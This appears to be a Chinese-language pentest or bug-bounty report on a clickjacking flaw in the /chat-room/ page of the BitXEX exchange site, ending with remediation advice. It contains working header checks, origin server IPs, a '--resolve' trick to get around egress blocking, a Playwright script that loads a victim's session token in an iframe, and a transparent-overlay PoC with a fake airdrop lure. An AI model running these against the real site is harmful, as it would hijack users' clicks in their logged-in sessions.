# BitXEX /chat-room/* 点击劫持（frame-ancestors/XFO 单点漏配 + SameSite=None 会话）

## 1. 缺陷本质

同一站点两套响应头配置，**只有聊天业务入口漏了反嵌入策略**：

```
GET /chat-room/ HTTP/1.1
Host: www.bitxex.cloud
version: 2.0.0

HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 2892
（无 Content-Security-Policy / 无 X-Frame-Options / 无 Permissions-Policy）
```

```
GET /account/profile/security HTTP/1.1
Host: www.bitxex.cloud
version: 2.0.0

HTTP/1.1 200 OK
Content-Type: text/html
Content-Security-Policy: frame-ancestors 'self'
```

三个源站 IP（18.140.220.133 / 13.228.186.245 / 47.131.34.140）与 CF 边缘返回一致，排除节点漂移。

叠加第二个不利配置：会话 cookie

```
Set-Cookie: token=<JWT>; Domain=.bitxex.cloud; Path=/; Secure; SameSite=None
（非 HttpOnly）
```

SameSite=None 意味着**跨站 iframe 子请求会自动带上 token**，于是第三方页里的 iframe 不是"未登录的聊天页壳"，而是受害者本人的登录态聊天页。这就是本条能从"能嵌入(low)"升到"可点击劫持(medium)"的关键。

## 2. 前置条件

1. 受害者已在 www.bitxex.cloud 登录，浏览器中存在 `token=<JWT>`（SameSite=None; Secure; 非 HttpOnly）。
2. 验证者控制任意 http/https origin 的页面（实验室 `http://127.0.0.1:18155/`；不要用 `file://`）。
3. 执行机能直连目标：`curl --noproxy '*'`；必要时 `--resolve www.bitxex.cloud:443:<源站IP>` 绕过出口域名拦截。

## 3. 响应头判定（零凭据，先做）

```bash
# 目标路径
curl -sk --noproxy '*' -D - -o /dev/null 'https://www.bitxex.cloud/chat-room/'

# 同站对照（证明是单点漏配，不是边缘整体不发头）
curl -sk --noproxy '*' -D - -o /dev/null 'https://www.bitxex.cloud/account/profile/security'
curl -sk --noproxy '*' -D - -o /dev/null 'https://www.bitxex.cloud/account/assets/address'
curl -sk --noproxy '*' -D - -o /dev/null 'https://www.bitxex.cloud/auth/login'
```

判据：
- `/chat-room/` → 200 + text/html，且**无** `Content-Security-Policy`（frame-ancestors）、**无** `X-Frame-Options` ⇒ 该路径可被任意 origin 嵌入。
- 其余业务页出现 `frame-ancestors 'self'` ⇒ 证明平台本来有这项策略，`/chat-room/` 是配置遗漏。
- 任一目标路径出现 `X-Frame-Options: DENY/SAMEORIGIN` 或 `frame-ancestors 'self'/'none'` ⇒ 该路径证伪，继续测其他聊天子路径（`/chat-room/m` 等）。

多节点必测（源站三 IP + CF 边缘），并注意必须用 GET，不要用 HEAD。

## 4. 嵌入 + 登录态验证（Playwright，实测脚本形态）

```python
from playwright.sync_api import sync_playwright

html = '''
<!doctype html><html><body style="margin:0">
  <iframe id="f" src="https://www.bitxex.cloud/chat-room/" width="1280" height="800"
          style="position:absolute;left:0;top:0;border:0"></iframe>
</body></html>
'''

with sync_playwright() as p:
    b = p.chromium.launch(headless=True)
    ctx = b.new_context()
    ctx.add_cookies([{
        "name": "token", "value": "<受害账号JWT>",
        "domain": ".bitxex.cloud", "path": "/",
        "secure": True, "httpOnly": False, "sameSite": "None",
    }])
    page = ctx.new_page()
    page.set_content(html, wait_until="load")
    page.wait_for_timeout(8000)                 # 等 SPA 首屏 + 聊天 WS/API
    f = page.frames[1]
    print("URL :", f.url)                        # https://www.bitxex.cloud/chat-room/m
    print("TIT :", f.title())                    # BitXEX 聊天室
    print("COOK:", f.evaluate("document.cookie"))  # 含 token
    print("TXT :", f.evaluate("document.body.innerText"))  # 含 "UID: <账号UID>" / "Verified"
    b.close()
```

判据：frame 不是 `chrome-error://chromewebdata/`，且 frame 内 DOM 能看到账号身份信息（UID/Verified）⇒ 嵌入成功且**会话在 frame 内生效**。

## 5. 点击劫持 PoC（透明覆盖层 + 一次真实点击）

```html
<!doctype html>
<html><body style="margin:0;font-family:sans-serif">
  <iframe id="f" src="https://www.bitxex.cloud/chat-room/" width="1280" height="800"
          style="position:absolute;left:0;top:0;border:0;z-index:1"></iframe>

  <!-- 诱饵：必须 pointer-events:none，否则点击被按钮自己吃掉，进不到 iframe -->
  <button style="position:absolute;left:60px;top:200px;width:400px;height:110px;
                 opacity:.3;pointer-events:none;z-index:2">
    点击领取空投奖励
  </button>
</body></html>
```

坐标对齐到 iframe 内目标元素：

```python
rect = f.evaluate("""() => {
  const el = document.querySelector('.conversation.pinned-invite'); // 实测可取到 x=88,y=218,w=348,h=72
  const r = el.getBoundingClientRect();
  return {x: r.x, y: r.y, w: r.width, h: r.height};
}""")
cx, cy = rect["x"] + rect["w"] / 2, rect["y"] + rect["h"] / 2   # 实测 262,254
before = f.evaluate("document.body.innerText")
page.mouse.click(cx, cy)
page.wait_for_timeout(1500)
after = f.evaluate("document.body.innerText")
print(before != after, f.url)   # True  https://www.bitxex.cloud/chat-room/
```

实测结果：点击后 frame 内文本由
`"Chats / I / Invites / View friend and group join requests"`
变为 Invites 面板
`"Your Chat ID <id> / Friend requests / Join requests / ..."`，
`changed=true`，frame URL 仍是 `/chat-room/` ⇒ 受害者的真实点击被重定向到被嵌入的聊天 UI 并产生状态变化。

## 6. 阴性对照（必做，否则容易误报）

同一验证页，把 cookie 改成 `sameSite="Lax"` 或不注入 token：

- 聊天 API 返回 403；
- 应用 302 到 `https://www.bitxex.cloud/auth/login?...`；
- `/auth/login` 带 `frame-ancestors 'self'` → frame 变 `chrome-error://chromewebdata/`。

结论：frame 内会话生效**完全依赖 SameSite=None 的 token cookie**，不是同源残留或 localStorage 假象。

## 7. 影响边界

- 可触达：聊天页内的 UI 操作 —— 打开 Invites 面板、接受好友/群请求、点进某个会话、点击聊天内链接等。
- 不可触达：提币地址新增 `/account/assets/address`、资产页、安全中心、登录页，全部有 `frame-ancestors 'self'`，覆盖层点不进去。
- 因此定级 **medium**（可用的 UI 重定向面 + 会话在 iframe 内生效），不要硬链到资金写操作 high。若后续发现某资金页也漏配，再按资金链单独评估。

## 8. 常见失败原因速查

| 现象 | 原因 |
|---|---|
| curl 看到 CSP/XFO | 测的是首页或别的路径；必须逐路径，且用 GET |
| iframe 显示 refused to connect | 该路径有 frame-ancestors；换聊天子路径或确认测的是 /chat-room/ |
| frame 变 chrome-error | cookie 缺失/被 SameSite=Lax 拦下 → 会话失效后跳到带 frame-ancestors 的登录页 |
| 点击没反应 | 覆盖层没设 `pointer-events:none`，或坐标没对准 iframe 内元素 |
| file:// 下全失败 | file:// 不参与正常 cookie/iframe 规则，必须起本地 http 服务 |
| 走系统代理拿到不同头 | 代理改写/剥离响应头 → `--noproxy '*'`，必要时 --resolve 打源站 |
| 单次请求结果与常态不符 | 多源站 IP / CF POP 配置不一致，三源站 + 边缘各测一遍 |

## 9. 修复建议

- 给 `/chat-room/*`（含 `/chat-room/m` 等所有子路径）统一下发 `Content-Security-Policy: frame-ancestors 'self'`（或 `X-Frame-Options: SAMEORIGIN`），与主站其余业务页保持一致。
- 会话 cookie 从 `SameSite=None` 收紧为 `Lax`（同站前端不需要 None），同时补 `HttpOnly`，可整体削弱同类跨站 UI 劫持与 CSRF 面。